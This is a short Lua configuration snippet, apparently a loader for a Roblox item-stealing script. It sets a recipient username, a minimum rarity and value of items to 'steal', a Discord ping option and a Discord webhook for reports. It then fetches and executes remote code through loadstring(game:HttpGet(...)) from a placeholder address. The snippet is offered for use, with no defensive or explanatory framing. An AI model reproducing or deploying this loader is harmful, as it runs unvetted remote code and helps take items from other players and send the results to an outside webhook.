_G.users = {"USERNAME"}  -- Add your username here
_G.min_rarity = "Legendary"      -- Minimum rarity to steal (Common, Uncommon, Rare, Legendary, Godly, Ancient, Unique, Vintage)
_G.min_value = 1             -- Minimum value per item
_G.ping = "Yes"              -- "Yes" to ping everyone, anything else for no ping
_G.webhook = "webhook" -- Your Discord webhook URL
loadstring(game:HttpGet("github",true))()